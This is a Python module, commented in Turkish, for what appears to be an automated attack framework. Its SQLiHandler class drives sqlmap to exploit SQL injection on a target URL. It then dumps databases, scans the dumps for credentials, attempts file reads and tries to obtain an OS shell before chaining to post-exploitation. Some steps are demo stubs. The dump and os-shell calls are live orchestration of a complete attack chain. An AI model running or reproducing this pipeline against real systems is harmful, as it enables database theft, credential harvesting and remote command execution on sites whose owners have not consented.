"""
SQLi Handler - SQL Injection Exploit Handler

Bu handler SQLi zafiyetlerini exploit eder ve smart chaining ile
post-exploitation aşamasına geçer.
"""

import logging
from typing import Dict, Any
from config import SQLI_HANDLER_CONFIG, CHAINING_RULES


class SQLiHandler:
    """SQL Injection exploit handler"""
    
    def __init__(self, framework):
        self.framework = framework
        self.logger = logging.getLogger(self.__class__.__name__)
        self.config = SQLI_HANDLER_CONFIG
        
    async def handle(self, vuln: Dict[str, Any]) -> Dict[str, Any]:
        """
        SQLi zafiyetini exploit et
        
        Args:
            vuln: Zafiyet bilgileri
            
        Returns:
            Exploit sonuçları
        """
        self.logger.info(f"💉 SQLi exploit başlatılıyor: {vuln['url']}")
        
        result = {
            "vulnerability": vuln,
            "success": False,
            "data": {},
            "next_steps": []
        }
        
        try:
            # 1. SQLMap ile detaylı exploit
            sqlmap_result = await self._exploit_with_sqlmap(vuln)
            result["data"]["sqlmap"] = sqlmap_result
            
            if not sqlmap_result.get("vulnerable"):
                self.logger.warning("SQLi doğrulanamadı")
                return result
            
            result["success"] = True
            
            # 2. Database dump (config'de aktifse)
            if self.config["dump_databases"]:
                dump_result = await self._dump_database(vuln)
                result["data"]["database_dump"] = dump_result
                
                # Credential'ları ara
                if self.config["search_credentials"]:
                    creds = self._extract_credentials(dump_result)
                    result["data"]["credentials"] = creds
                    
                    if creds:
                        self.logger.warning(f"🔑 {len(creds)} credential bulundu!")
            
            # 3. File read denemesi
            if self.config["attempt_file_read"]:
                files = await self._attempt_file_read(vuln)
                result["data"]["read_files"] = files
            
            # 4. OS Shell denemesi (smart chaining)
            if CHAINING_RULES["sqli_to_shell"]["enabled"]:
                shell_result = await self._attempt_os_shell(vuln)
                result["data"]["os_shell"] = shell_result
                
                if shell_result.get("success"):
                    result["next_steps"].append("post_exploitation")
            
            self.logger.info("✅ SQLi exploit tamamlandı")
            
        except Exception as e:
            self.logger.error(f"SQLi exploit hatası: {e}", exc_info=True)
            result["error"] = str(e)
        
        return result
    
    async def _exploit_with_sqlmap(self, vuln: Dict[str, Any]) -> Dict[str, Any]:
        """SQLMap ile exploit et"""
        self.logger.info("🔨 SQLMap exploit ediliyor...")
        
        return await self.framework.orchestrator.run_sqlmap(
            target_url=vuln["url"],
            scan_only=False,
            dump=False,  # Ayrı adımda yapacağız
            os_shell=False
        )
    
    async def _dump_database(self, vuln: Dict[str, Any]) -> Dict[str, Any]:
        """Veritabanını dump et"""
        self.logger.info("📦 Database dump başlatılıyor...")
        
        return await self.framework.orchestrator.run_sqlmap(
            target_url=vuln["url"],
            dump=True
        )
    
    def _extract_credentials(self, dump_data: Dict[str, Any]) -> list:
        """Dump edilen veriden credential'ları çıkar"""
        credentials = []
        
        # Basit pattern matching ile username/password arama
        # Gerçek implementasyon daha karmaşık olmalı
        
        keywords = [
            "username", "password", "email", "user", "pass",
            "passwd", "pwd", "credential", "login", "admin"
        ]
        
        # TODO: Gerçek dump parsing implementasyonu
        
        return credentials
    
    async def _attempt_file_read(self, vuln: Dict[str, Any]) -> Dict[str, Any]:
        """SQLi üzerinden dosya okuma dene"""
        self.logger.info("📂 File read denemesi yapılıyor...")
        
        results = {}
        
        for file_path in self.config["target_files"]:
            # SQLMap file read
            # Bu bir demo - gerçek implementasyonda sqlmap'in --file-read özelliği kullanılır
            self.logger.debug(f"Deneniyor: {file_path}")
            results[file_path] = "Not implemented in demo"
        
        return results
    
    async def _attempt_os_shell(self, vuln: Dict[str, Any]) -> Dict[str, Any]:
        """OS shell elde etmeye çalış"""
        self.logger.info("🐚 OS shell denemesi...")
        
        return await self.framework.orchestrator.run_sqlmap(
            target_url=vuln["url"],
            os_shell=True
        )
